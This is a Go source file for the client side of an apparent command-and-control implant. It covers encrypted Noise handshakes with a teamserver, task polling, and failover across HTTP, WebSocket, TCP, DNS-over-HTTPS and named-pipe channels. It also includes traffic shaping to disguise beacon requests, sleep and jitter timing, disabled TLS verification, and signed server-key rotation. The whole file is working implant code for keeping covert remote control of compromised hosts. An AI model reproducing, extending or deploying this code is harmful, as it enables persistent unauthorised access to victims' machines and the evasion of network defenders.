package main

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/tls"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"sort"
	"strings"
	"sync"
	"time"

	"github.com/flynn/noise"
	"google.golang.org/protobuf/proto"

	pb "github.com/cyberstrike/cyberstrike/gen/go/cyberstrike/v1"
	"github.com/cyberstrike/cyberstrike/internal/hbpolicy"
	"github.com/cyberstrike/cyberstrike/internal/noisechan"
	"github.com/cyberstrike/cyberstrike/internal/provision"
	"github.com/cyberstrike/cyberstrike/internal/serverkey"
	"github.com/cyberstrike/cyberstrike/internal/shaping"
	"github.com/cyberstrike/cyberstrike/internal/wire"
)

var (
	errTransportLost    = errors.New("implant: transport lost")
	errKeyEpochConflict = errors.New("implant: transport key epoch conflict")
)

type endpointState struct {
	URL       string
	Transport string
	Priority  uint32
}

type implantClient struct {
	cfg         provision.ImplantConfig
	http        *http.Client
	ws          *wsClient
	wsEndpoint  string
	tcp         net.Conn
	tcpEndpoint string
	tcpMu       sync.Mutex
	static      noise.DHKey
	peerStatic  []byte
	// previousPeerStatic retains the previous server static key during a
	// rotation grace window. If a rekey handshake fails while the server has
	// not yet adopted the new key, handshake() can fall back to it once.
	previousPeerStatic []byte
	previousPeerEpoch  uint32

	endpoints      []endpointState
	endpointIdx    int
	edgeKey        []byte
	profile        *shaping.Profile
	profileVersion uint32
	beacon         bool
	// M9 shaping canary rollout state: a staged candidate profile, the saved
	// baseline configuration for rollback and the active probe bookkeeping.
	stagedShaping         *stagedShapingProfile
	baselineShaping       baselineShapingState
	candidateActive       bool
	probeDue              bool
	probeRetryAfterReport bool
	rolloutDeadline       time.Time

	send        *noise.CipherState
	recv        *noise.CipherState
	sessionID   string
	transportID string
	sendSeq     uint64
	lastRecvSeq uint64
	// epoch is the key epoch of the current transport (from the handshake
	// response). rekeyTo is the epoch a pending rekey handshake should ask for.
	epoch           uint32
	rekeyTo         uint32
	handshakeAt     time.Time
	bytesSinceRekey uint64
	sleepSec        uint32
	jitterPct       uint32
	longTailPct     uint32
	workWindow      string
	window          *hbpolicy.Window
	// Session traffic policy (M11 rate governance): soft upload budget for
	// chunked Blob/OOB results and task start rate; zero means unlimited.
	blobKbps    uint32
	tasksPerMin uint32
	// serverKeyEpoch is the Teamserver static Noise key epoch currently used
	// by peerStatic. coldRootPubKey verifies ServerKeyUpdate control frames;
	// rejectedServerKeyEpoch suppresses duplicate warnings for a bad epoch.
	serverKeyEpoch         uint32
	coldRootPubKey         ed25519.PublicKey
	rejectedServerKeyEpoch uint32
}

func newImplantClient(cfg provision.ImplantConfig) (*implantClient, error) {
	static, err := cfg.StaticKey()
	if err != nil {
		return nil, err
	}
	peer, err := cfg.PeerStatic()
	if err != nil {
		return nil, err
	}
	coldRoot, err := cfg.ColdRootKey()
	if err != nil {
		return nil, err
	}
	if static.Public == nil || len(static.Public) != 32 {
		return nil, errors.New("implant: derived static public key is invalid")
	}
	c := &implantClient{
		cfg: cfg,
		http: &http.Client{
			Timeout: 20 * time.Second,
			Transport: &http.Transport{
				Proxy: http.ProxyFromEnvironment,
				// Outer TLS is only the disposable carrier; the real
				// authentication boundary is L2 Noise_IK. Do not pin the
				// outer certificate so SSL-inspection proxies remain usable.
				TLSClientConfig:   &tls.Config{InsecureSkipVerify: true},
				ForceAttemptHTTP2: true,
			},
		},
		static: static, peerStatic: peer,
		sleepSec: cfg.SleepSec, jitterPct: cfg.JitterPct,
		serverKeyEpoch: cfg.PeerStaticEpoch(), coldRootPubKey: coldRoot,
	}
	c.adoptPersistedServerKey()
	pipeName := ""
	// transport is used for both config/serverURL logging and SMB detection;
	// keep a dedicated pipeName only when the primary endpoint is a named pipe.
	if len(cfg.Endpoints) > 0 {
		for _, ep := range cfg.Endpoints {
			tr := strings.ToLower(strings.TrimSpace(ep.Transport))
			uri := strings.TrimSpace(ep.URL)
			if tr == "" {
				lower := strings.ToLower(uri)
				switch {
				case strings.HasPrefix(lower, "pipe://"), strings.HasPrefix(lower, `\\.\pipe\`):
					tr = "smb"
				case strings.HasPrefix(lower, "ws://"), strings.HasPrefix(lower, "wss://"):
					tr = "ws"
				case strings.HasPrefix(lower, "tcp://"):
					tr = "tcp"
				case strings.HasPrefix(lower, "doh://"), strings.HasPrefix(lower, "dohs://"), strings.HasPrefix(lower, "doh+http://"):
					tr = "doh"
				}
			}
			if tr == "smb" || tr == "pipe" {
				name := strings.TrimPrefix(uri, "pipe://")
				name = strings.TrimSpace(name)
				if name != "" {
					if path, normErr := normalizePipePath(name); normErr == nil {
						pipeName = path
					}
				}
				uri = "http://pipe.local"
				tr = "smb"
			}
			c.endpoints = append(c.endpoints, endpointState{URL: strings.TrimRight(uri, "/"), Transport: tr, Priority: ep.Priority})
		}
		// Prefer an HTTP(S)/WS primary over a pipe if mixed, unless the first
		// configured endpoint is a pipe; the pipe dialer below is only used
		// when the chosen endpoint is smb.
	} else {
		transport := "http"
		if cfg.Edge != nil {
			transport = "edge"
		}
		lowerURL := strings.ToLower(strings.TrimSpace(cfg.ServerURL))
		switch {
		case strings.HasPrefix(lowerURL, "pipe://"):
			pipeName = strings.TrimSpace(cfg.ServerURL[len("pipe://"):])
			transport = "smb"
		case strings.HasPrefix(lowerURL, `\\.\pipe\`):
			pipeName = strings.TrimSpace(cfg.ServerURL)
			transport = "smb"
		case strings.HasPrefix(lowerURL, "ws://") || strings.HasPrefix(lowerURL, "wss://"):
			transport = "ws"
		case strings.HasPrefix(lowerURL, "tcp://"):
			transport = "tcp"
		case strings.HasPrefix(lowerURL, "doh://") || strings.HasPrefix(lowerURL, "dohs://") || strings.HasPrefix(lowerURL, "doh+http://"):
			transport = "doh"
		}
		urlStr := strings.TrimRight(cfg.ServerURL, "/")
		if pipeName != "" {
			urlStr = "http://pipe.local"
		}
		c.endpoints = []endpointState{{URL: urlStr, Transport: transport}}
	}
	if pipeName != "" {
		name := pipeName
		c.http = &http.Client{
			Timeout: 20 * time.Second,
			Transport: &http.Transport{
				DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
					return dialNamedPipe(name)
				},
			},
		}
	}
	sort.SliceStable(c.endpoints, func(i, j int) bool { return c.endpoints[i].Priority < c.endpoints[j].Priority })
	if cfg.Edge != nil {
		key, err := cfg.EdgeGateKey()
		if err != nil {
			return nil, err
		}
		c.edgeKey = key
		if len(cfg.Edge.Profiles) == 0 {
			return nil, errors.New("implant: edge config has no profiles")
		}
		p := cfg.Edge.Profiles[0]
		if err := p.Spec.Normalize(); err != nil {
			return nil, fmt.Errorf("implant: edge profile: %w", err)
		}
		c.profile = &p.Spec
		c.profileVersion = p.Version
	}
	if cfg.Beacon != nil {
		key, err := cfg.Beacon.GateKeyBytes()
		if err != nil {
			return nil, err
		}
		c.edgeKey = key
		p := cfg.Beacon.Spec
		if err := p.Normalize(); err != nil {
			return nil, fmt.Errorf("implant: beacon profile: %w", err)
		}
		c.profile = &p
		c.profileVersion = cfg.Beacon.Version
		if c.profileVersion == 0 {
			c.profileVersion = 1
		}
		c.beacon = true
	}
	// Drop key-bearing fields from the in-memory config now that the derived
	// static key, peer keys and profile/gate key have been copied out.
	c.cfg.PrivateKey = ""
	c.cfg.ServerPublicKey = ""
	c.cfg.ColdRootPublicKey = ""
	c.cfg.Edge = nil
	c.cfg.Beacon = nil
	return c, nil
}

func (c *implantClient) currentEndpoint() endpointState {
	if len(c.endpoints) == 0 {
		return endpointState{URL: strings.TrimRight(c.cfg.ServerURL, "/"), Transport: "http"}
	}
	if c.endpointIdx < 0 || c.endpointIdx >= len(c.endpoints) {
		c.endpointIdx = 0
	}
	return c.endpoints[c.endpointIdx]
}

func (c *implantClient) rotateEndpoint() {
	if len(c.endpoints) > 1 {
		c.endpointIdx = (c.endpointIdx + 1) % len(c.endpoints)
	}
}

// SetEndpoints applies a ControlMessage.UpdateEndpoints migration order.
func (c *implantClient) SetEndpoints(candidates []*pb.EndpointCandidate) {
	now := time.Now().UTC()
	var next []endpointState
	for _, ep := range candidates {
		uri := strings.TrimRight(strings.TrimSpace(ep.GetUri()), "/")
		if uri == "" {
			continue
		}
		if ts := ep.GetNotBefore(); ts != nil && now.Before(ts.AsTime()) {
			continue
		}
		if ts := ep.GetExpiresAt(); ts != nil && !ts.AsTime().IsZero() && now.After(ts.AsTime()) {
			continue
		}
		transport := ep.GetTransport()
		if transport == "" {
			lowerURI := strings.ToLower(uri)
			if strings.HasPrefix(lowerURI, "ws://") || strings.HasPrefix(lowerURI, "wss://") {
				transport = "ws"
			} else if c.profile != nil {
				transport = "edge"
			} else {
				transport = "http"
			}
		}
		next = append(next, endpointState{URL: uri, Transport: transport, Priority: ep.GetPriority()})
	}
	if len(next) == 0 {
		return
	}
	sort.SliceStable(next, func(i, j int) bool { return next[i].Priority < next[j].Priority })
	c.endpoints = next
	c.endpointIdx = 0
}

func (c *implantClient) resetTransport() {
	if c.ws != nil {
		c.ws.close()
		c.ws = nil
		c.wsEndpoint = ""
	}
	c.closeTCP()
	c.send, c.recv = nil, nil
	c.sessionID, c.transportID = "", ""
	c.sendSeq, c.lastRecvSeq = 0, 0
	// Drop the epoch so the next handshake adopts whatever epoch the server
	// persisted (it may have advanced while our response was lost). The
	// applied sleep/jitter/work window stay in effect until the new transport
	// re-delivers the heartbeat policy.
	c.epoch, c.rekeyTo = 0, 0
	c.bytesSinceRekey = 0
	// Close idle HTTP connections so Named Pipe / WS / keepalive sockets are
	// not leaked across rekeys or transport resets.
	if c.http != nil {
		c.http.CloseIdleConnections()
	}
}

func (c *implantClient) postRaw(ctx context.Context, method, urlStr, host string, header map[string]string, body []byte) ([]byte, int, error) {
	req, err := http.NewRequestWithContext(ctx, method, urlStr, bytes.NewReader(body))
	if err != nil {
		return nil, 0, err
	}
	if host != "" {
		req.Host = host
	}
	for k, v := range header {
		req.Header.Set(k, v)
	}
	resp, err := c.http.Do(req)
	if err != nil {
		return nil, 0, err
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(io.LimitReader(resp.Body, 8<<20))
	if err != nil {
		return nil, resp.StatusCode, err
	}
	return data, resp.StatusCode, nil
}

func (c *implantClient) post(ctx context.Context, path string, body []byte, header map[string]string, transportID string) ([]byte, int, error) {
	ep := c.currentEndpoint()
	lowerURL := strings.ToLower(ep.URL)
	tr := strings.ToLower(strings.TrimSpace(ep.Transport))
	urlIsWS := strings.HasPrefix(lowerURL, "ws://") || strings.HasPrefix(lowerURL, "wss://")
	urlIsTCP := strings.HasPrefix(lowerURL, "tcp://")
	urlIsDoH := strings.HasPrefix(lowerURL, "doh://") || strings.HasPrefix(lowerURL, "dohs://") || strings.HasPrefix(lowerURL, "doh+http://")
	if tr == "tcp" || (tr == "" && urlIsTCP) {
		return c.postTCP(ctx, ep, body, transportID)
	}
	if tr == "doh" || tr == "dohs" || (tr == "" && urlIsDoH) {
		return c.postDoH(ctx, ep, body, transportID)
	}
	if c.beacon {
		if tr == "ws" || tr == "wss" || urlIsWS {
			return c.postBeaconWS(ctx, ep, body, transportID)
		}
		return c.postBeaconHTTP(ctx, ep, body, transportID, header)
	}
	edgeWS := c.profile != nil && (ep.Transport == "ws" || ep.Transport == "wss" || ep.Transport == "edge-ws" ||
		(urlIsWS && (ep.Transport == "" || ep.Transport == "edge")))
	edgeMode := c.profile != nil && !edgeWS && (ep.Transport == "" || ep.Transport == "edge")
	isWS := ep.Transport == "ws" || ep.Transport == "wss" ||
		(urlIsWS && (ep.Transport == "" || ep.Transport == "ws" || ep.Transport == "wss"))
	if edgeWS {
		return c.postEdgeWS(ctx, ep, body, transportID)
	}
	if isWS && !edgeMode {
		return c.postWS(ctx, ep, body, transportID)
	}
	if edgeMode {
		shaped, err := shaping.EncodeRequest(*c.profile, c.edgeKey, c.cfg.ListenerID, c.profileVersion, body, time.Now().UTC())
		if err != nil {
			return nil, 0, err
		}
		for k, v := range header {
			shaped.Header[k] = v
		}
		urlStr := ep.URL + shaped.Path
		if shaped.Query != "" {
			urlStr += "?" + shaped.Query
		}
		data, status, err := c.postRaw(ctx, shaped.Method, urlStr, shaped.Host, shaped.Header, shaped.Body)
		if err != nil {
			c.rotateEndpoint()
			return nil, 0, fmt.Errorf("implant: edge post: %w", err)
		}
		if status < 200 || status >= 300 {
			c.rotateEndpoint()
			return nil, status, fmt.Errorf("implant: edge response status %d", status)
		}
		decoded, err := shaping.DecodeResponsePayload(*c.profile, data)
		if err != nil {
			c.rotateEndpoint()
			return nil, status, fmt.Errorf("implant: invalid shaped response: %w", err)
		}
		return decoded, status, nil
	}
	urlStr := ep.URL + path
	data, status, err := c.postRaw(ctx, http.MethodPost, urlStr, "", header, body)
	if err != nil {
		c.rotateEndpoint()
		return nil, 0, err
	}
	return data, status, nil
}

// postWS carries handshake/poll frames over the RFC6455 /v1/ws endpoint.
// Frame layout matches gateway.ws.go:
//   - handshake: 0x01 + HandshakeMessage
//   - poll:      0x02 + uint16BE(len(transportID)) + transportID + SealedEnvelope
func (c *implantClient) postWS(ctx context.Context, ep endpointState, body []byte, transportID string) ([]byte, int, error) {
	if err := ctx.Err(); err != nil {
		return nil, 0, err
	}
	wsURL := ep.URL
	if !strings.HasPrefix(strings.ToLower(wsURL), "ws://") && !strings.HasPrefix(strings.ToLower(wsURL), "wss://") {
		lower := strings.ToLower(wsURL)
		if strings.HasPrefix(lower, "https://") {
			wsURL = "wss://" + wsURL[len("https://"):]
		} else if strings.HasPrefix(lower, "http://") {
			wsURL = "ws://" + wsURL[len("http://"):]
		}
	}
	wsURL = strings.TrimRight(wsURL, "/") + "/v1/ws"
	if c.ws == nil || c.wsEndpoint != wsURL {
		if c.ws != nil {
			c.ws.close()
			c.ws = nil
		}
		dialCtx, cancel := context.WithTimeout(ctx, 15*time.Second)
		defer cancel()
		wsConn, status, err := wsDial(dialCtx, wsURL, nil)
		if err != nil {
			// Preserve gateway HTTP status codes on upgrade rejection.
			c.rotateEndpoint()
			return nil, status, fmt.Errorf("implant: ws dial %s: %w", wsURL, err)
		}
		c.ws = wsConn
		c.wsEndpoint = wsURL
	}
	var frame []byte
	if transportID == "" {
		frame = make([]byte, 1+len(body))
		frame[0] = 1
		copy(frame[1:], body)
	} else {
		tid := []byte(transportID)
		frame = make([]byte, 1+2+len(tid)+len(body))
		frame[0] = 2
		frame[1] = byte(len(tid) >> 8)
		frame[2] = byte(len(tid))
		copy(frame[3:], tid)
		copy(frame[3+len(tid):], body)
	}
	out, status, errMsg, err := c.ws.exchange(frame)
	if err != nil {
		c.ws.close()
		c.ws = nil
		c.wsEndpoint = ""
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: ws exchange: %w", err)
	}
	if status != http.StatusOK {
		// Do not leave a half-dead WS socket cached after an application
		// rejection; close it so the next exchange re-dials cleanly.
		c.ws.close()
		c.ws = nil
		c.wsEndpoint = ""
		return []byte(errMsg), status, nil
	}
	return out, http.StatusOK, nil
}

// edgeWSBaseURL resolves the public WS upgrade URL for an edge endpoint from
// the configured L1 shaping profile. The profile must accept GET on Paths[0].
func (c *implantClient) edgeWSBaseURL(ep endpointState) (string, error) {
	if c.profile == nil {
		return "", errors.New("implant: edge ws requires a shaping profile")
	}
	if !c.profile.MethodAllowed(http.MethodGet) {
		return "", errors.New("implant: edge ws profile does not allow GET")
	}
	if len(c.profile.Paths) == 0 {
		return "", errors.New("implant: edge ws profile has no paths")
	}
	return strings.TrimRight(ep.URL, "/") + c.profile.Paths[0], nil
}

// dialEdgeWS opens the shaped L1 WebSocket upgrade. The L1 gate token is
// attached in the configured header or query location and the Host header
// follows the profile so edge admission accepts the upgrade.
func (c *implantClient) dialEdgeWS(ctx context.Context, wsBase string) (*wsClient, int, error) {
	token, _, err := shaping.GenerateGateToken(*c.profile, c.edgeKey, c.cfg.ListenerID, c.profileVersion, time.Now().UTC())
	if err != nil {
		return nil, 0, fmt.Errorf("implant: edge ws gate token: %w", err)
	}
	headers := map[string]string{}
	if host := c.profile.DefaultRequestHost(); host != "" {
		headers["Host"] = host
	}
	dialURL := wsBase
	if c.profile.Gate.TokenIn == shaping.TokenInQuery {
		sep := "?"
		if strings.Contains(dialURL, "?") {
			sep = "&"
		}
		dialURL += sep + url.QueryEscape(c.profile.Gate.TokenParam) + "=" + url.QueryEscape(token)
	} else {
		headers[c.profile.Gate.TokenHeader] = token
	}
	return wsDial(ctx, dialURL, headers)
}

// postEdgeWS carries /v1/ws action frames over an L1-shaped WebSocket edge
// carrier. Each message body is a standard gateway WS frame (0x01 handshake or
// 0x02 poll+transportID+SealedEnvelope), wrapped in the shaping profile's
// JSON envelope; the edge unwraps it, forwards Path=/v1/ws with
// X-CS-WS-Action, and shapes the gateway reply back.
func (c *implantClient) postEdgeWS(ctx context.Context, ep endpointState, body []byte, transportID string) ([]byte, int, error) {
	if err := ctx.Err(); err != nil {
		return nil, 0, err
	}
	wsBase, err := c.edgeWSBaseURL(ep)
	if err != nil {
		c.rotateEndpoint()
		return nil, 0, err
	}
	cacheKey := wsBase + "|" + c.profile.DefaultRequestHost()
	if c.ws == nil || c.wsEndpoint != cacheKey {
		if c.ws != nil {
			c.ws.close()
			c.ws = nil
		}
		dialCtx, cancel := context.WithTimeout(ctx, 15*time.Second)
		defer cancel()
		wsConn, status, derr := c.dialEdgeWS(dialCtx, wsBase)
		if derr != nil {
			c.rotateEndpoint()
			return nil, status, fmt.Errorf("implant: edge ws dial %s: %w", wsBase, derr)
		}
		c.ws = wsConn
		c.wsEndpoint = cacheKey
	}
	var frame []byte
	if transportID == "" {
		frame = make([]byte, 1+len(body))
		frame[0] = 1
		copy(frame[1:], body)
	} else {
		tid := []byte(transportID)
		frame = make([]byte, 3+len(tid)+len(body))
		frame[0] = 2
		frame[1] = byte(len(tid) >> 8)
		frame[2] = byte(len(tid))
		copy(frame[3:], tid)
		copy(frame[3+len(tid):], body)
	}
	shaped, err := shaping.EncodeRequest(*c.profile, c.edgeKey, c.cfg.ListenerID, c.profileVersion, frame, time.Now().UTC())
	if err != nil {
		return nil, 0, err
	}
	raw, err := c.ws.exchangeRaw(shaped.Body)
	if err != nil {
		c.ws.close()
		c.ws = nil
		c.wsEndpoint = ""
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: edge ws exchange: %w", err)
	}
	decoded, err := shaping.DecodeResponsePayload(*c.profile, raw)
	if err != nil {
		c.ws.close()
		c.ws = nil
		c.wsEndpoint = ""
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: invalid shaped ws response: %w", err)
	}
	out, status, errMsg, err := decodeWSGatewayReply(decoded)
	if err != nil {
		c.ws.close()
		c.ws = nil
		c.wsEndpoint = ""
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: edge ws reply: %w", err)
	}
	if status != http.StatusOK {
		c.ws.close()
		c.ws = nil
		c.wsEndpoint = ""
		return []byte(errMsg), status, nil
	}
	return out, http.StatusOK, nil
}

// handshake performs a Noise_IK handshake and establishes a transport.
// requestedEpoch is 0 for a fresh/adopting handshake, the current epoch for a
// reconnect, or current+1 to ratchet the key epoch.
func (c *implantClient) handshake(ctx context.Context, requestedEpoch uint32) error {
	err := c.handshakeWithPeer(ctx, c.peerStatic, requestedEpoch)
	if err == nil {
		return nil
	}
	// During a server-key rotation grace window the server may still only
	// accept the previous static key. Retain the previous key as a fallback
	// (dual-slot) until the new key succeeds, rather than permanently losing
	// connectivity after a failed rekey.
	if len(c.previousPeerStatic) > 0 && !bytes.Equal(c.previousPeerStatic, c.peerStatic) {
		if fbErr := c.handshakeWithPeer(ctx, c.previousPeerStatic, requestedEpoch); fbErr == nil {
			c.peerStatic = append([]byte(nil), c.previousPeerStatic...)
			c.previousPeerStatic = nil
			c.previousPeerEpoch = 0
			return nil
		}
	}
	return err
}

func (c *implantClient) handshakeWithPeer(ctx context.Context, peerStatic []byte, requestedEpoch uint32) error {
	report := collectCheckin(c.cfg)
	reportBytes, err := proto.Marshal(report)
	if err != nil {
		return fmt.Errorf("implant: marshal checkin: %w", err)
	}
	hs, err := noisechan.NewInitiator(c.static, peerStatic)
	if err != nil {
		return err
	}
	msg1, _, _, err := hs.WriteMessage(nil, reportBytes)
	if err != nil {
		return fmt.Errorf("implant: write handshake: %w", err)
	}
	reqBytes, err := proto.Marshal(&pb.HandshakeMessage{NoiseMessage: msg1, KeyEpoch: requestedEpoch})
	if err != nil {
		return err
	}
	data, status, err := c.post(ctx, "/v1/handshake", reqBytes, nil, "")
	if err != nil {
		return fmt.Errorf("implant: handshake post: %w", err)
	}
	if status == http.StatusConflict {
		return errKeyEpochConflict
	}
	if status != http.StatusOK {
		return fmt.Errorf("implant: handshake rejected: status %d: %s", status, snippet(data))
	}
	var hsResp pb.HandshakeMessage
	if err := proto.Unmarshal(data, &hsResp); err != nil {
		return fmt.Errorf("implant: unmarshal handshake response: %w", err)
	}
	ackBytes, sendCS, recvCS, err := hs.ReadMessage(nil, hsResp.GetNoiseMessage())
	if err != nil || sendCS == nil || recvCS == nil {
		return fmt.Errorf("implant: finish handshake: %w", err)
	}
	var ack pb.CheckinAck
	if err := proto.Unmarshal(ackBytes, &ack); err != nil {
		return fmt.Errorf("implant: unmarshal ack: %w", err)
	}
	if ack.GetSessionId() == "" || ack.GetTransportId() == "" {
		return errors.New("implant: checkin ack missing session or transport id")
	}
	c.send, c.recv = sendCS, recvCS
	c.sessionID, c.transportID = ack.GetSessionId(), ack.GetTransportId()
	c.sendSeq, c.lastRecvSeq = 0, 0
	c.epoch = hsResp.GetKeyEpoch()
	if c.epoch == 0 {
		c.epoch = 1
	}
	if e := hsResp.GetServerKeyEpoch(); e > 0 {
		c.serverKeyEpoch = e
		c.rejectedServerKeyEpoch = 0
	}
	c.rekeyTo = 0
	c.handshakeAt = time.Now()
	c.bytesSinceRekey = 0
	if ack.GetSleepSec() > 0 {
		sleep := ack.GetSleepSec()
		if sleep > hbpolicy.MaxSleepSec {
			sleep = hbpolicy.MaxSleepSec
		}
		c.sleepSec = sleep
	}
	if ack.GetJitterPct() > 0 {
		jitter := ack.GetJitterPct()
		if jitter > hbpolicy.MaxJitterPct {
			jitter = hbpolicy.MaxJitterPct
		}
		c.jitterPct = jitter
	}
	return nil
}

func (c *implantClient) poll(ctx context.Context, bundle *pb.FrameBundle) (*pb.FrameBundle, error) {
	if c.send == nil || c.recv == nil || c.transportID == "" {
		return nil, errTransportLost
	}
	plain, err := wire.EncodeFrameBundle(bundle)
	if err != nil {
		return nil, err
	}
	c.sendSeq++
	ct, err := noisechan.Seal(c.send, c.sendSeq, plain)
	if err != nil {
		return nil, err
	}
	reqBytes, err := proto.Marshal(&pb.SealedEnvelope{KeyEpoch: c.epoch, Sequence: c.sendSeq, Ciphertext: ct})
	if err != nil {
		return nil, err
	}
	data, status, err := c.post(ctx, "/v1/poll", reqBytes, map[string]string{"X-CS-Transport": c.transportID}, c.transportID)
	if err != nil {
		return nil, fmt.Errorf("implant: poll post: %w", err)
	}
	c.bytesSinceRekey += uint64(len(reqBytes)) + uint64(len(data))
	if status == http.StatusUnauthorized || status == http.StatusNotFound || status == http.StatusConflict {
		return nil, errTransportLost
	}
	if status != http.StatusOK {
		return nil, fmt.Errorf("implant: poll rejected: status %d: %s", status, snippet(data))
	}
	var env pb.SealedEnvelope
	if err := proto.Unmarshal(data, &env); err != nil {
		return nil, fmt.Errorf("implant: unmarshal poll envelope: %w", err)
	}
	if env.GetSequence() <= c.lastRecvSeq {
		return nil, errors.New("implant: replayed poll response")
	}
	respPlain, err := noisechan.Open(c.recv, env.GetSequence(), env.GetCiphertext())
	if err != nil {
		return nil, err
	}
	c.lastRecvSeq = env.GetSequence()
	resp, err := wire.DecodeFrameBundle(respPlain)
	if err != nil {
		return nil, err
	}
	return resp, nil
}

func snippet(b []byte) string {
	if len(b) > 200 {
		b = b[:200]
	}
	return strings.TrimSpace(string(b))
}

// applyServerKeyUpdate verifies a cold-root signed ServerKeyUpdate and adopts
// the new server static key for subsequent handshakes. Adoption sets rekeyTo
// so the current transport is replaced with one negotiated under the new key
// (the old transport remains usable for polling until then). Duplicate or
// older epochs are ignored; a rejected epoch is remembered so the server's
// idempotent re-delivery does not spam warnings.
func (c *implantClient) applyServerKeyUpdate(upd *pb.ServerKeyUpdate) (bool, error) {
	if upd == nil {
		return false, nil
	}
	epoch := upd.GetEpoch()
	if epoch == 0 || epoch <= c.serverKeyEpoch {
		return false, nil
	}
	if epoch == c.rejectedServerKeyEpoch {
		return false, nil
	}
	if len(c.coldRootPubKey) != ed25519.PublicKeySize {
		c.rejectedServerKeyEpoch = epoch
		return false, errors.New("implant: no cold-root verify key configured; ignoring server key update")
	}
	publicKey := upd.GetPublicKey()
	if len(publicKey) != 32 || !serverkey.VerifyRotation(c.coldRootPubKey, epoch, publicKey, upd.GetSignature()) {
		c.rejectedServerKeyEpoch = epoch
		return false, errors.New("implant: invalid server key update signature")
	}
	// Dual-slot: keep the previous server key for fallback if the next rekey
	// fails before the server has finished rotating its accepted slots.
	c.previousPeerStatic = append([]byte(nil), c.peerStatic...)
	c.previousPeerEpoch = c.serverKeyEpoch
	c.peerStatic = append([]byte(nil), publicKey...)
	c.serverKeyEpoch = epoch
	c.rejectedServerKeyEpoch = 0
	c.persistServerKey()
	if c.epoch > 0 && c.rekeyTo <= c.epoch {
		c.rekeyTo = c.epoch + 1
	}
	return true, nil
}

// adoptPersistedServerKey reloads the last rotated server static key from
// disk so a restart does not regress to the embedded bootstrap key.
func (c *implantClient) adoptPersistedServerKey() {
	if c.cfg.ConfigPath == "" {
		return
	}
	raw, err := os.ReadFile(c.cfg.ConfigPath + ".peerkey")
	if err != nil || len(raw) == 0 {
		return
	}
	var persisted struct {
		Epoch     uint32 `json:"epoch"`
		PublicKey []byte `json:"public_key"`
	}
	if json.Unmarshal(raw, &persisted) != nil || persisted.Epoch <= c.serverKeyEpoch || len(persisted.PublicKey) != 32 {
		return
	}
	c.previousPeerStatic = append([]byte(nil), c.peerStatic...)
	c.previousPeerEpoch = c.serverKeyEpoch
	c.peerStatic = persisted.PublicKey
	c.serverKeyEpoch = persisted.Epoch
}

func (c *implantClient) persistServerKey() {
	if c.cfg.ConfigPath == "" || c.serverKeyEpoch == 0 || len(c.peerStatic) != 32 {
		return
	}
	raw, err := json.Marshal(struct {
		Epoch     uint32 `json:"epoch"`
		PublicKey []byte `json:"public_key"`
	}{Epoch: c.serverKeyEpoch, PublicKey: c.peerStatic})
	if err != nil {
		return
	}
	_ = os.WriteFile(c.cfg.ConfigPath+".peerkey", raw, 0o600)
}
